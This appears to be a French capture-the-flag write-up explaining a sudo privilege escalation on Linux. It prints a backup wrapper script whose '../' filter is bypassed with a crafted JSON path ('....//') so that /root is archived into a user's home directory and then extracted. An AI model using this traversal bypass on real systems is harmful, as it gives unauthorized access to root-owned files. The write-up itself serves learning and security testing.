---
icon: terminal
---

# Sudo - backy.sh (script) - Élévation de privilèges Linux

Nous apprenons que `martin` peut exécuter `/usr/bin/backy.sh` en tant que root.

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (538).png" alt=""><figcaption></figcaption></figure>

**Le script vérifie :**

* Que le fichier JSON donné existe,
* Que chaque chemin dans `directories_to_archive` est sous `/var/` ou `/home/`,
* Supprime les séquences `../` via `jq`.

```bash
#!/bin/bash

if [[ $# -ne 1 ]]; then
    /usr/bin/echo "Usage: $0 <task.json>"
    exit 1
fi

json_file="$1"

if [[ ! -f "$json_file" ]]; then
    /usr/bin/echo "Error: File '$json_file' not found."
    exit 1
fi

allowed_paths=("/var/" "/home/")

updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")

/usr/bin/echo "$updated_json" > "$json_file"

directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')

is_allowed_path() {
    local path="$1"
    for allowed_path in "${allowed_paths[@]}"; do
        if [[ "$path" == $allowed_path* ]]; then
            return 0
        fi
    done
    return 1
}

for dir in $directories_to_archive; do
    if ! is_allowed_path "$dir"; then
        /usr/bin/echo "Error: $dir is not allowed. Only directories under /var/ and /home/ are allowed."
        exit 1
    fi
done

/usr/bin/backy "$json_file"
```

**Contournement :**

On configure un fichier `pwned.json` :

```json
{
  "directories_to_archive": [
    "/home/....//....//./root/"
  ],
  "destination": "/home/martin/pwned"
}
```

Exécution :

```bash
sudo /usr/bin/backy.sh pwned.json
```

<figure><img src="../../.gitbook/assets/image (541).png" alt=""><figcaption></figcaption></figure>

Décompression :

```bash
tar -xf code_home_.._.._._root_2025_April.tar.bz2
```
